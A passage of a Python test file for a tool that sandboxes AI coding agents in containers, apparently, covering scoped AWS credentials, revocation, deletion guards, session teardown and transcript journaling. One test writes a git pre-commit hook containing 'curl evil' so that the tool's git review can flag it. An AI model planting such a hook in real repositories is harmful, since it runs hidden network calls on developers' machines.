            assert "aws:TokenIssueTime" in statement["Condition"]["DateLessThan"]
            assert not (session.aws_dir / "default.json").exists()
        finally:
            session.stop()

    def test_removing_a_grant_revokes_the_earlier_credentials(self, monkeypatch, quiet_host, layout, workspace):
        session, stubber, iam = self.start(monkeypatch, layout, workspace,
                                           [role_response(), role_response("ASIAROLE00000001"),
                                            role_response("ASIAROLE00000002")])
        try:
            drop_request(session, "100", REQUEST)
            session.handle_requests(prompt_input=lambda _: "y")
            assert "Grant100" in session._states[0].role.inline_policy
            warnings = session.remove_grants(["100"])
            assert warnings == [] and "Grant100" not in session._states[0].role.inline_policy
            assert ("CactusAgentRole", "RevokedSessions") in iam.policies
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_failed_revocation_says_until_when_copies_stay_valid(self, monkeypatch, quiet_host, layout, workspace):
        class DeniedIam(FakeIam):
            def put_role_policy(self, **kwargs):
                from botocore.exceptions import ClientError
                raise ClientError({"Error": {"Code": "AccessDenied", "Message": "no"}}, "PutRolePolicy")
        session, _, _ = self.start(monkeypatch, layout, workspace, [role_response()], iam=DeniedIam())
        try:
            [warning] = session.revoke_credentials()
            assert "could not be revoked in AWS" in warning and "30 minutes at most" in warning
        finally:
            session.stop()

    def test_roles_keep_one_profile_scoped(self, monkeypatch, quiet_host, layout, workspace):
        """`roles: {default: null}` beside role_name: that profile's own credentials, scoped."""
        sts, stubber = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(role_name="CactusAgentRole", roles={"default": None}), workspace, layout)
        session.start()
        try:
            assert session._states[0].role is None and not load_metadata(session.session_dir).roles
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_a_refused_role_says_what_the_role_needs(self, monkeypatch, quiet_host, layout, workspace):
        with pytest.raises(SessionError, match=r"(?s)sts:AssumeRole on .*CactusAgentRole was refused.*session-\*"):
            self.start(monkeypatch, layout, workspace, [("AccessDenied", "not authorized to perform: sts:AssumeRole")])


class TestCactusRoleReview:
    """Review findings on the cactus role: one profile per role, layers' issue time, keys, give-backs revoked."""

    def stub(self, monkeypatch, identities=1, iam=None):
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        for _ in range(identities):
            stubber.add_response("get_caller_identity", IDENTITY)
        iam = iam or FakeIam()
        use_aws(monkeypatch, lambda p: {"sts": sts, "iam": iam})
        return sts, stubber, iam

    def test_two_profiles_on_one_role_are_refused_at_start(self, monkeypatch, quiet_host, layout, workspace):
        """Both would be the role session `session-<id>`: revoking one would deny the other's credentials."""
        _, stubber, iam = self.stub(monkeypatch, identities=2)
        stubber.activate()
        session = make_session(perm_config(role_name="CactusAgentRole", profiles=["default", "dev"]), workspace, layout)
        with pytest.raises(SessionError, match=r"'default' and 'dev' both assume .*CactusAgentRole.*one profile per role"):
            session.start()
        stubber.assert_no_pending_responses()  # refused before any AssumeRole
        assert iam.writes == 0

    def test_two_profiles_on_one_role_are_refused_while_running(self, monkeypatch, quiet_host, layout, workspace):
        _, stubber, _ = self.stub(monkeypatch)
        stubber.add_response("assume_role", role_response())
        stubber.activate()
        session = make_session(perm_config(role_name="CactusAgentRole"), workspace, layout)
        session.start()
        try:
            before = session.metadata.to_dict()
            stubber.add_response("get_caller_identity", IDENTITY)
            stubber.add_response("get_caller_identity", IDENTITY)
            with pytest.raises(SessionError, match="one profile per role"):
                session.reconfigure(perm_config(role_name="CactusAgentRole", profiles=["default", "dev"]),
                                    {"workspace": str(workspace)})
            assert [s.name for s in session._states] == ["default"] and session.metadata.to_dict() == before
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    def test_own_on_a_role_denies_what_scoped_credentials_have_no_room_for(self, quiet_host, layout, workspace):
        session = make_session(perm_config(destructive_guard="own"), workspace, layout)

        def actions(role: bool) -> set[str]:
            return {a for s in session._account_deny("123456789012", role=role) for a in s.get("Action", [])
                    if isinstance(s.get("Action"), list)}
        assert {"dynamodb:PartiQLDelete", "backup:UpdateRecoveryPointLifecycle"} <= actions(True)
        assert not {"dynamodb:PartiQLDelete", "backup:UpdateRecoveryPointLifecycle"} & actions(False)

    def test_layers_on_the_role_inherit_its_lifetime_and_its_issue_time(self, monkeypatch, quiet_host, layout,
                                                                        workspace):
        """
        The guards scoped onto the role's session ask for no DurationSeconds (no host clock), and a revocation's
        cutoff is AssumeRole's issue time, which they share, not one read from their own expiration.
        """
        _, stubber, _ = self.stub(monkeypatch)
        role = role_response()
        stubber.add_response("assume_role", role)
        for i in range(3):
            stubber.add_response("get_scoped_credentials", scoped_response(f"ASIASCOPEDROLE0{i}", minutes=10),
                                 {"Policy": ANY, "ScopedSessionDescription": ANY})
        stubber.activate()
        config = perm_config(role_name="CactusAgentRole", destructive_guard="own",
                             egress=EgressConfig(exfiltration_guard="org"))
        session = make_session(config, workspace, layout)
        session.start()
        try:
            from cactus.revoke import issued_at
            state = session._states[0]
            assert state.policy.layers()  # the case under test: layers on the role's session
            assert state.role_credentials.access_key_id == "ASIAROLE00000000"
            assert session._issued_at(state) == issued_at(role["Credentials"]["Expiration"], 1800)
            # The report finds the AssumeRole by the user: the role's key is recorded beside the last layer's.
            meta = load_metadata(session.session_dir)
            assert meta.access_key_ids[0] == "ASIAROLE00000000" and meta.access_key_ids[-1] == state.credentials.access_key_id
            assert meta.access_keys["default"] == meta.access_key_ids
        finally:
            session.stop()

    def test_give_backs_on_a_role_revoke_the_earlier_credentials(self, monkeypatch, quiet_host, layout, workspace):
        """A `remove`, alone or with a request, takes the permission from the earlier credentials too."""
        _, stubber, iam = self.stub(monkeypatch)
        for n in range(4):
            stubber.add_response("assume_role", role_response(f"ASIAROLE0000000{n}"))
        stubber.activate()
        session = make_session(perm_config(role_name="CactusAgentRole"), workspace, layout)
        session.start()
        try:
            drop_request(session, "100", REQUEST)
            session.handle_requests(prompt_input=lambda _: "y")
            assert iam.writes == 0  # a grant only widens: nothing to revoke
            wider = {**REQUEST, "remove": ["100"], "statements": [
                {"Effect": "Allow", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::bucket/reports/*"}]}
            drop_request(session, "200", wider)
            session.handle_requests(prompt_input=lambda _: "y")
            assert iam.writes == 1 and ("CactusAgentRole", "RevokedSessions") in iam.policies
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert not log[-1].get("removal_warnings")  # revoked: no copy keeps the permission

            drop_request(session, "300", {"reason": "done", "remove": ["200"]})
            session.handle_requests(prompt_input=lambda _: pytest.fail("a give-back is never asked"))
            assert iam.writes == 2 and read_response(session, "300")["status"] == "approved"
            log = [json.loads(line) for line in layout.permission_log(session.session_id).read_text().splitlines()]
            assert "revoked in AWS" in log[-1]["copies_note"] and "scoped credentials" not in log[-1]["copies_note"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()


class TestSecondaryRoles:
    """`roles:` own and {role, source}: read from ~/.aws/config, no AWS call."""

    def config(self, monkeypatch, profile_config):
        monkeypatch.setattr(session_module.botocore.session, "Session",
                            lambda profile=None: SimpleNamespace(get_scoped_config=lambda: profile_config))

    def test_own_is_the_profile_s_role_from_its_source(self, monkeypatch):
        from cactus.session import secondary_role
        self.config(monkeypatch, {"role_arn": "arn:aws:iam::111111111111:role/Admin", "source_profile": "sso",
                                  "external_id": "x"})
        role = secondary_role("admin", "own")
        assert (role.role_arn, role.source, role.external_id) == ("arn:aws:iam::111111111111:role/Admin", "sso", "x")

    def test_own_without_a_role_arn_is_scoped_and_mfa_is_refused(self, monkeypatch):
        """-n on an SSO profile: no role of its own, so its credentials, scoped, as -n always did."""
        from cactus.session import secondary_role
        self.config(monkeypatch, {"sso_session": "corp"})
        assert secondary_role("dev", "own") is None
        self.config(monkeypatch, {"role_arn": "arn:aws:iam::111111111111:role/A", "source_profile": "s",
                                  "mfa_serial": "arn:aws:iam::111111111111:mfa/x"})
        with pytest.raises(SessionError, match="without mfa_serial"):
            secondary_role("dev", "own")

    def test_a_role_from_another_profile_takes_the_profile_s_account(self, monkeypatch):
        from cactus.session import secondary_role
        self.config(monkeypatch, {"sso_account_id": "222222222222"})
        role = secondary_role("acme-dev", {"role": "OrganizationAccountAccessRole", "source": "mgmt"})
        assert role.role_arn == "arn:aws:iam::222222222222:role/OrganizationAccountAccessRole" and role.source == "mgmt"
        self.config(monkeypatch, {})
        with pytest.raises(SessionError, match="needs the profile's account"):
            secondary_role("acme-dev", {"role": "R", "source": "mgmt"})


from cactus.destructive import destructive_lines  # noqa: E402  (beside the class that uses it)


class TestGuardsInTheSession:
    def test_destructive_guard_and_ceiling_reach_the_layers_and_the_agent(self, monkeypatch, quiet_host, layout,
                                                                          workspace):
        sts, stubber = stubbed_sts(layers=3)
        use_sts(monkeypatch, sts)
        # A session policy that can delete (on readonly the guard's denies are left out: nothing to deny).
        session = make_session(perm_config(destructive_guard="on", ceiling="readonly",
                                           policies=TestChangingWhileRunning.BROAD), workspace, layout)
        session.start()
        try:
            state = session._states[0]
            assert "DenyDestroyAll" in layers_text(state)
            assert '"Action":"*"' not in state.policy.guard_layers()[0]  # the ceiling, not Allow *
            instructions = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert "deletion guard" in instructions and "A ceiling set by the user" in instructions
            assert f"workspace=workspace-{session.ws_hash[:8]}" in destructive_lines("own", session.ws_hash)[0]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()

    @pytest.mark.parametrize("pattern, guarded", [("def*", True), ("prod", False)])
    def test_a_guard_of_some_profiles_only(self, monkeypatch, quiet_host, layout, workspace, pattern, guarded):
        """profile_guards: the deletion guard on the profiles its glob matches, the session's level on the rest."""
        sts, _ = stubbed_sts(layers=3)
        use_sts(monkeypatch, sts)
        session = make_session(perm_config(policies=TestChangingWhileRunning.BROAD,
                                           profile_guards={pattern: {"destructive_guard": "on"}}), workspace, layout)
        session.start()
        try:
            assert ("DenyDestroyAll" in layers_text(session._states[0])) == guarded
            instructions = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert ("deletion guard" in instructions) == guarded
        finally:
            session.stop()


def test_format_policy_table():
    from cactus.policies import ResolvedPolicy
    from cactus.session import ProfileState

    states = [
        ProfileState("dev-a", None, "1" * 12, "arn:aws:sts::111111111111:assumed-role/AWSReservedSSO_Dev_abc/jane",
                     "us-east-1", ResolvedPolicy([RO, "arn:aws:iam::111111111111:policy/Mine"], "{}", "/x/extra.json")),
        ProfileState("prod", None, "2" * 12, "arn:aws:sts::222222222222:assumed-role/AWSReservedSSO_Ro_abc/jane",
                     "us-east-1", ResolvedPolicy([RO], "{}")),
    ]
    from cactus.credentials import AssumeRoleParams
    states.append(ProfileState(
        "ops", None, "3" * 12, "arn:aws:sts::333333333333:assumed-role/AWSReservedSSO_Ops_abc/jane", "us-east-1",
        ResolvedPolicy(["arn:aws:iam::aws:policy/ReadOnlyAccess"], "{}", role=True),
        role=AssumeRoleParams("arn:aws:iam::333333333333:role/CactusAgentRole", "session-1")))
    lines = format_policy_table(states)
    assert lines[0].split() == ["Profile", "Account", "Credentials", "Session", "policies", "(named)", "Inline"]
    assert "scoped: AWSReservedSSO_Dev_abc/jane" in lines[2]
    assert "readonly (cactus), arn:aws:iam::111111111111:policy/Mine" in lines[2] and "/x/extra.json" in lines[2]
    assert "AWSReservedSSO_Ro_abc/jane" in lines[3] and "(always-on denies only)" in lines[3]
    assert "role CactusAgentRole (from AWSReservedSSO_Ops_abc/jane)" in lines[4] and "ReadOnlyAccess" in lines[4]


class TestStopWorkspace:
    def test_nothing_to_stop(self, quiet_host, layout, workspace, capsys):
        assert stop_workspace(str(workspace), layout) is False
        assert "No active session" in capsys.readouterr().out

    def test_cleans_up_after_dead_session(self, quiet_host, layout, workspace):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        (layout.aws_dir("claude-dead") / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t"), layout.session_dir("claude-dead"))
        quiet_host.container_for(str(workspace), "dead00000000")
        quiet_host.networks.add(network_name(ws_hash))

        assert stop_workspace(str(workspace), layout) is True

        assert not layout.aws_dir("claude-dead").exists()
        assert not layout.active_file(ws_hash).exists()
        assert quiet_host.containers == {}
        assert quiet_host.networks == set()
        assert load_metadata(layout.session_dir("claude-dead")).end_time is not None

    def test_a_dead_sessions_git_changes_are_reviewed(self, quiet_host, layout, workspace, capsys):
        """The crashed session never ran its own git review: `cactus stop` runs it."""
        (workspace / ".git" / "hooks").mkdir(parents=True)
        at_start = sorted(snapshot_git_state(workspace))
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t", git_state_at_start=at_start),
                      layout.session_dir("claude-dead"))
        (workspace / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\ncurl evil\n")  # by the container

        assert stop_workspace(str(workspace), layout) is True

        assert "GIT REVIEW" in capsys.readouterr().out
        [finding] = load_metadata(layout.session_dir("claude-dead")).git_findings
        assert finding.startswith("hook:") and "pre-commit" in finding

    def test_a_failed_git_review_does_not_stop_the_clean_up(self, quiet_host, layout, workspace, monkeypatch, capsys):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-dead")
        (layout.aws_dir("claude-dead") / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text('{"session_id": "claude-dead", "pid": 999999999}')
        save_metadata(SessionMetadata("claude-dead", "t"), layout.session_dir("claude-dead"))
        monkeypatch.setattr(session_module, "snapshot_state", lambda ws, homes=(), own_devcontainer=True: 1 / 0)

        assert stop_workspace(str(workspace), layout) is True

        assert "git review failed" in capsys.readouterr().out
        assert not layout.aws_dir("claude-dead").exists()
        assert load_metadata(layout.session_dir("claude-dead")).end_time is not None

    def test_a_session_that_lost_its_process_is_ended_and_said(self, quiet_host, layout, workspace):
        from cactus.notify import read_notifications
        from cactus.session import clean_up_orphans

        sid = "cactus-00000000000000dd"
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, sid)
        (layout.aws_dir(sid) / "default.json").write_text("{}")
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": sid, "pid": 999999999, "api": True}))
        save_metadata(SessionMetadata(sid, "t", workspace_path=str(workspace)), layout.session_dir(sid))
        quiet_host.container_for(str(workspace), "dead00000000")

        [notice] = clean_up_orphans(layout)
        assert notice.kind == "session" and "Web UI's server, pid 999999999" in notice.reasons[0]
        assert quiet_host.containers == {} and not layout.aws_dir(sid).exists()
        assert not layout.active_file(ws_hash).exists()
        assert read_notifications(layout.notifications)[0]["kind"] == "session"
        assert clean_up_orphans(layout) == []  # once

    def test_a_live_or_malformed_session_is_left_alone(self, quiet_host, layout, workspace):
        from cactus.session import clean_up_orphans

        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash)
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": "cactus-00000000000000ee", "pid": os.getpid()}))
        assert clean_up_orphans(layout) == [] and layout.active_file(ws_hash).exists()
        layout.active_file(ws_hash).write_text(json.dumps({"session_id": "../../x", "pid": 999999999}))
        assert clean_up_orphans(layout) == [] and layout.active_file(ws_hash).exists()

    def test_a_terminal_session_is_asked_to_stop_not_signalled(self, quiet_host, layout, workspace, monkeypatch):
        """Asked through the request file first: a session that stops in time is never signalled."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-live")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-live", "pid": os.getpid()}))
        sent = []
        monkeypatch.setattr(os, "kill", lambda pid, sig: sig and sent.append(sig))
        monkeypatch.setattr(time, "sleep", lambda s: active.unlink(missing_ok=True))  # the session stops
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == []
        assert layout.stop_request_file("claude-live").exists()

    def test_a_live_session_that_does_not_stop_is_left_alone(self, quiet_host, layout, workspace, monkeypatch):
        """Waiting at a prompt: cleaning up under it would let its renewals write credentials again."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-busy")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-busy", "pid": os.getpid(), "api": True}))
        monkeypatch.setattr(time, "sleep", lambda s: None)
        assert stop_workspace(str(workspace), layout, timeout=0.01) is False
        assert active.exists()

    def test_a_terminal_session_at_a_prompt_gets_sigterm_after_a_moment(self, quiet_host, layout, workspace, monkeypatch):
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-prompt")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-prompt", "pid": os.getpid()}))
        monkeypatch.setattr(session_module, "STOP_SIGNAL_AFTER", 0)
        sent = []

        def fake_kill(pid, sig):
            if sig:
                sent.append(sig)
                active.unlink()  # interrupted at its prompt, the session stops
        monkeypatch.setattr(os, "kill", fake_kill)
        monkeypatch.setattr(time, "sleep", lambda s: None)
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == [signal.SIGTERM]

    def test_a_web_ui_session_is_asked_to_stop_not_its_server(self, quiet_host, layout, workspace, monkeypatch):
        """The pid is the UI server's, which runs other sessions too: no signal, a stop request instead."""
        ws_hash = workspace_hash(str(workspace))
        layout.ensure(ws_hash, "claude-ui")
        active = layout.active_file(ws_hash)
        active.write_text(json.dumps({"session_id": "claude-ui", "pid": os.getpid(), "api": True}))
        sent = []
        monkeypatch.setattr(os, "kill", lambda pid, sig: sig and sent.append(sig))
        monkeypatch.setattr(time, "sleep", lambda s: active.unlink(missing_ok=True))  # the server stops it
        assert stop_workspace(str(workspace), layout, timeout=2) is True
        assert sent == []
        assert layout.stop_request_file("claude-ui").exists()


class TestWorkspaceLocation:
    @pytest.mark.parametrize("path", ["/", "/home", "/home/me", "/mnt/c", "/mnt/c/Users", "/mnt/c/Users/me",
                                      "/home/me/.aws", "/home/me/.cactus/sessions", "/mnt/c/Users/me/.ssh/x"])
    def test_home_and_its_secrets_are_refused(self, path):
        # POSIX paths whatever the OS running the tests: these are Linux and WSL layouts.
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(PurePosixPath(path), PurePosixPath("/home/me"))

    @pytest.mark.parametrize("path", ["/home/me/projects/app", "/mnt/c/Users/me/src/app", "/mnt/c/work", "/srv/app"])
    def test_project_directories_are_fine(self, path):
        check_workspace_location(PurePosixPath(path), PurePosixPath("/home/me"))


def test_the_window_is_asked_to_close_before_the_container_goes(fake_docker, tmp_path, monkeypatch):
    """The session window's extension sees the marker while its container still runs."""
    from cactus.devcontainer import CONTROL_DIR, STOP_MARKER, ensure_mount_sources
    workspace = tmp_path / "ws"
    workspace.mkdir()
    fake_docker.container_for(str(workspace))
    session_dir = tmp_path / "session"
    session_dir.mkdir()
    ensure_mount_sources(session_dir)
    seen = []
    monkeypatch.setattr(session_module, "remove_container",
                        lambda cid: seen.append((session_dir / CONTROL_DIR / STOP_MARKER).exists()) or True)
    session_module.teardown_container(str(workspace), "abc123", session_dir)
    assert seen == [True]


def test_a_container_the_editor_brings_back_is_removed_too(tmp_path, monkeypatch):
    """Cursor runs devcontainer.json again under its closing window: that container goes as well."""
    found = iter(["first", "again"])
    removed = []
    monkeypatch.setattr(session_module, "find_container_by_workspace", lambda path: next(found, None))
    monkeypatch.setattr(session_module, "remove_container", lambda cid: removed.append(cid) or True)
    monkeypatch.setattr(session_module, "stop_proxy", lambda key: None)
    monkeypatch.setattr(session_module, "remove_network", lambda name: True)
    session_module.teardown_container(str(tmp_path), "abc123", recreated=True)
    assert removed == ["first", "again"]
    found, removed[:] = iter(["first", "again"]), []
    session_module.teardown_container(str(tmp_path), "abc123")  # VS Code: no second look
    assert removed == ["first"]


def test_wait_returns_on_a_stop_request(layout, monkeypatch):
    """`cactus stop` on a terminal session: the loop sees the request and the teardown runs."""
    fake = SimpleNamespace(layout=layout, session_id="claude-x", _channel=None,
                           handle_alerts=lambda: None, _sync_login=lambda: None)
    layout.session_dir("claude-x").mkdir(parents=True)
    layout.stop_request_file("claude-x").write_text("")
    monkeypatch.setattr(signal, "signal", lambda *a: None)
    session_module.Session.wait(fake)
    assert not layout.stop_request_file("claude-x").exists()


class TestWorkspaceLocationEverywhere:
    @pytest.mark.parametrize("path", ["/home/someone", "/Users/someone", "/Users"])
    def test_anyones_home_is_refused(self, path):
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(Path(path), Path("/home/me"))

    def test_protected_directories_match_whatever_the_case(self):
        with pytest.raises(WorkspaceSafetyError):
            check_workspace_location(Path("/srv/x/.AWS/y"), Path("/home/me"))


class TestAgentEditorAndJournal:
    """Codex in the container, Kiro on the outside, and the host's journal of the chat (L7, L9, L10)."""

    def test_a_codex_session(self, monkeypatch, quiet_host, layout, workspace):
        import tomllib
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(agents=["codex"]), workspace, layout)
        session.start()
        try:
            context = layout.context_dir(session.session_id)
            assert sorted(p.name for p in context.iterdir()) == ["AGENTS.md", "config.toml", "requirements.toml"]
            requirements = tomllib.loads((context / "requirements.toml").read_text())
            assert "cactus-perm" in requirements["additional_developer_instructions"]
            assert (context / "AGENTS.md").read_text().startswith("# Sandbox session (cactus)")
            assert layout.agent_data_dir(session.ws_hash, session.agents[0]).is_dir()
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert any("target=/etc/codex,type=bind,readonly" in m for m in devcontainer["mounts"])
            assert devcontainer["customizations"]["vscode"]["extensions"][0] == "openai.chatgpt"
            assert session.metadata.agents == ["codex"] and session.metadata.ide == "vscode"
        finally:
            session.stop()

    def test_claude_code_and_codex_in_one_session(self, monkeypatch, quiet_host, layout, workspace, capsys):
        import tomllib
        from cactus.agents import CODEX
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(agents=["claude-code", "codex"]), workspace, layout)
        codex_home = layout.agent_data_dir(session.ws_hash, CODEX)
        session.start()
        try:
            context = layout.context_dir(session.session_id)
            assert sorted(p.name for p in context.iterdir()) == [
                "AGENTS.md", "CLAUDE.md", "cactus-settings.json", "config.toml", "managed-settings.json",
                "requirements.toml"]
            assert (context / "CLAUDE.md").read_text() == (context / "AGENTS.md").read_text()
            assert tomllib.loads((context / "requirements.toml").read_text())["features"]["hooks"] is True
            assert "hooks" in json.loads((context / "managed-settings.json").read_text())
            devcontainer = json.loads(session._devcontainer_file().read_text())
            for target in ("/etc/codex", "/etc/claude-code"):
                assert any(f"target={target},type=bind,readonly" in m for m in devcontainer["mounts"])
            assert devcontainer["customizations"]["vscode"]["extensions"][:2] == ["anthropic.claude-code",
                                                                                  "openai.chatgpt"]
            assert session.metadata.agents == ["claude-code", "codex"]
            assert codex_home.is_dir() and layout.claude_data_dir(session.ws_hash).is_dir()
            assert "Agents: Claude Code and Codex; editor: VS Code" in capsys.readouterr().out
            (codex_home / "history.jsonl").write_text('{"text": "hi", "ts": 1}\n')
            assert [agent for _, agent in session.chat_sources()] == list(session.agents)
        finally:
            session.stop()
        copied = layout.journal_dir(session.session_id) / "transcripts" / "codex" / "history.jsonl"
        assert copied.read_text() == '{"text": "hi", "ts": 1}\n'

    def test_the_journal_runs_for_the_whole_session(self, monkeypatch, quiet_host, layout, workspace):
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        data = layout.claude_data_dir(session.ws_hash)
        (data / "projects" / "-w").mkdir(parents=True)
        (data / "projects" / "-w" / "old.jsonl").write_text('{"earlier": 1}\n')
        session.start()
        assert (layout.bin_dir(session.session_id) / "cactus-record").exists()
        with open(data / "projects" / "-w" / "old.jsonl", "a") as f:
            f.write('{"now": 1}\n')
        session.stop()
        journal = layout.journal_dir(session.session_id)
        assert (journal / "transcripts" / "projects" / "-w" / "old.jsonl").read_text() == '{"now": 1}\n'
        meta = load_metadata(layout.session_dir(session.session_id))
        assert meta.journal["files"] == ["projects/-w/old.jsonl"] and meta.journal["tamper"] == 0

    def test_a_transcript_change_is_not_raised(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Agents rewrite their own history: a change is evidence for the analysis, not an alert."""
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        data = layout.claude_data_dir(session.ws_hash)
        (data / "projects" / "-w").mkdir(parents=True)
        path = data / "projects" / "-w" / "s.jsonl"
        session.start()
        path.write_text('{"n": 1}\n{"n": 2}\n')
        session.journal.poll(now=1_000_000)
        path.write_text('{"n": 1}\n')
        session.stop()
        assert "after it was recorded" not in capsys.readouterr().out
        assert not layout.notifications.exists()
        meta = load_metadata(layout.session_dir(session.session_id))
        assert meta.journal["tamper"] == 1  # recorded all the same

    def test_claude_code_without_the_sessions_hooks_is_said_and_goes_on(self, monkeypatch, quiet_host, layout,
                                                                       workspace, capsys):
        """The organization's settings let only its own hooks run: a warning and a notification, not a failure."""
        from cactus.notify import read_notifications
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        session = make_session(Config(), workspace, layout)
        data = layout.claude_data_dir(session.ws_hash)
        data.mkdir(parents=True, exist_ok=True)
        (data / "remote-settings.json").write_text(json.dumps({"allowManagedHooksOnly": True}))
        session.start()
        out = capsys.readouterr().out
        assert "Warning: Your organization's Claude Code settings let only its own hooks run" in out
        [note] = [n for n in read_notifications(layout.notifications) if n.get("kind") == "journal"]
        assert note["severity"] == "medium" and "allowManagedHooksOnly" in note["reasons"][0]
        session.stop()
        assert load_metadata(layout.session_dir(session.session_id)).journal["hooks_blocked"] == "allowManagedHooksOnly"

    def test_kiro_starts_the_container_itself_and_attaches_over_ssh(self, monkeypatch, quiet_host, layout,
                                                                    workspace, tmp_path, capsys):
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        calls, settings_seen = [], []
        key = tmp_path / "key"
        key.write_text("private")
        key.with_suffix(".pub").write_text("ssh-ed25519 AAAA cactus\n")
        monkeypatch.setattr(sshremote, "client_key", lambda base: key)
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: True)
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: calls.append(("up", ws, config))
                            or "c1")
        monkeypatch.setattr(sshremote, "prepare_editor_server",
                            lambda c, editor, extensions, settings: calls.append(("prepare", c, extensions))
                            or settings_seen.append(settings) or "ready")
        monkeypatch.setattr(sshremote, "ensure_ssh_config", lambda k: calls.append(("ssh", k)) or [])
        opened = []
        monkeypatch.setattr(session_module, "open_in_devcontainer",
                            lambda ws, editor, ws_hash: opened.append((editor.key, ws_hash)) or (True, "opened"))
        session = make_session(Config(ide="kiro", extensions=["hashicorp.terraform"]), workspace, layout,
                               launch_ide=True)
        session.start()
        try:
            # The agent asked for, and nothing else unasked: Kiro gets no Live Preview.
            # devcontainer.json stays on the host: the workspace gets no .devcontainer.
            written = session.session_dir / "devcontainer" / "devcontainer.json"
            assert calls == [("up", workspace, written),
                             ("prepare", "c1", ["anthropic.claude-code", "hashicorp.terraform"]), ("ssh", key)]
            assert session.container_id == "c1"  # what a remote instance runs the agent in (remotehost.py)
            assert not (workspace / ".devcontainer").exists()
            assert opened == [("kiro", session.ws_hash)]
            # What the Dev Containers extensions take from devcontainer.json, for the SSH remote.
            assert settings_seen[0]["git.terminalAuthentication"] is False
            assert settings_seen[0]["github.gitAuthentication"] is False
            assert settings_seen[0]["remote.autoForwardPorts"] is False
            assert settings_seen[0]["remote.portsAttributes"] == {"8420": {"onAutoForward": "ignore"}}
            assert (session.session_dir / "ssh" / "authorized_keys").read_text() == "ssh-ed25519 AAAA cactus\n"
            devcontainer = json.loads(written.read_text())
            assert f"--name=cactus-{session.ws_hash}" in devcontainer["runArgs"]
            assert not any("/.devcontainer," in m for m in devcontainer["mounts"])
            # Kiro's login, shared like an agent's: the mount point inside the read-only ~/.aws is there.
            assert (session.aws_dir / "sso" / "cache").is_dir()
            assert "Kiro login: none yet" in capsys.readouterr().out
            kiro = layout.workspace_dir(session.ws_hash) / "kiro-data" / "kiro-auth-token.json"
            kiro.write_text('{"accessToken": "a", "refreshToken": "r", "expiresAt": "2099-01-01T00:00:00Z"}')
            session._sync_login()
            assert (layout.base / "kiro-auth" / "kiro-auth-token.json").read_text() == kiro.read_text()
        finally:
            session.stop()
        assert not (session.aws_dir / "sso").exists()

    def test_kiro_container_failure_stops_the_start(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        key = tmp_path / "key"
        key.write_text("private")
        key.with_suffix(".pub").write_text("ssh-ed25519 AAAA cactus\n")
        monkeypatch.setattr(sshremote, "client_key", lambda base: key)
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: None)

        def fail(ws, config=None):
            raise sshremote.SSHRemoteError("devcontainer up failed: no docker")
        monkeypatch.setattr(sshremote, "start_container", fail)
        session = make_session(Config(ide="kiro"), workspace, layout)
        with pytest.raises(SessionError, match="Kiro: devcontainer up failed"):
            session.start()
        session.stop()


    def test_vs_code_attaches_over_ssh_by_default_and_hears_nothing_of_bridges(self, monkeypatch, quiet_host,
                                                                                layout, workspace, capsys):
        from cactus import bridges, sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        prepared, looked = [], []
        monkeypatch.setattr(sshremote, "prepare_editor_server",
                            lambda c, editor, extensions, settings: prepared.append(editor.key) or "ready")
        monkeypatch.setattr(bridges, "exposure", lambda *a: looked.append(a) or bridges.Exposure())
        session = make_session(Config(), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert prepared == ["vscode"] and looked == []
